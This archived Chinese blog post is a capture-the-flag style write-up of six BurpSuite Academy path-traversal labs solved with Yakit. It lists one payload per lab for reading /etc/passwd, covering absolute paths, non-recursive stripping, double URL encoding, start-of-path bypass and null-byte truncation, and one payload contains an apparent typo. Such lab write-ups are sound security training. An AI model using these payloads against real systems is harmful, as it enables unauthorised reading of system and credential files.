---
title: Yakit打BurpSuite靶场—路径遍历篇
author: Tajang
blog_name: Hack Your Heart
blog_url: https://h4cker.zip/
source_url: https://h4cker.zip/8c804b
published_at: '2025-03-17'
archived_at: '2027-01-02'
category: 01-web-security
tags:
- 路径遍历
- 00截断
- 二重URL编码
summary: 临渊羡鱼，不如退而结网
license: 版权归原作者所有
content_hash: sha256:30796b90bbb281d612012e9067b80cf1a8554a631c774b96bfa4846d4739c2c2
---

> **原文标题**：Yakit打BurpSuite靶场—路径遍历篇
> **作者 / 博客**：Tajang（[Hack Your Heart](https://h4cker.zip/)）
> **原文链接**：<https://h4cker.zip/8c804b>
> **发布日期**：2025-03-17 ｜ **归档日期**：2027-01-02
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

![Yakit打BurpSuite靶场—路径遍历篇](./images/01.webp)

![Blur image](./images/01.webp)

Mar 17, 2025

2 min

中文

[路径遍历](/tags/%E8%B7%AF%E5%BE%84%E9%81%8D%E5%8E%86/) /

[00截断](/tags/00%E6%88%AA%E6%96%AD/) /

[二重URL编码](/tags/%E4%BA%8C%E9%87%8Durl%E7%BC%96%E7%A0%81/)

#### Lab 1

**File path traversal, simple case**

```http
../../../../../../etc/passwd
```

#### Lab 2

File path traversal, traversal sequences blocked with absolute path bypass

```http
/etc/passwd
```

#### Lab 3

File path traversal, traversal sequences stripped non-recursively

```http
....//....//....//....//....//etc/passwd
```

#### Lab 4

File path traversal, traversal sequences stripped with superfluous URL-decode

```http
..%252F..%252F..%252F..%252Fetc%252Fpasswd
```

#### Lab 5

File path traversal, validation of start of path

```http
/var/www/images/../../../../etc.passwd
```

#### Lab 6

File path traversal, validation of file extension with null byte bypass

```http
../../../../etc/passwd%00.jpg
```
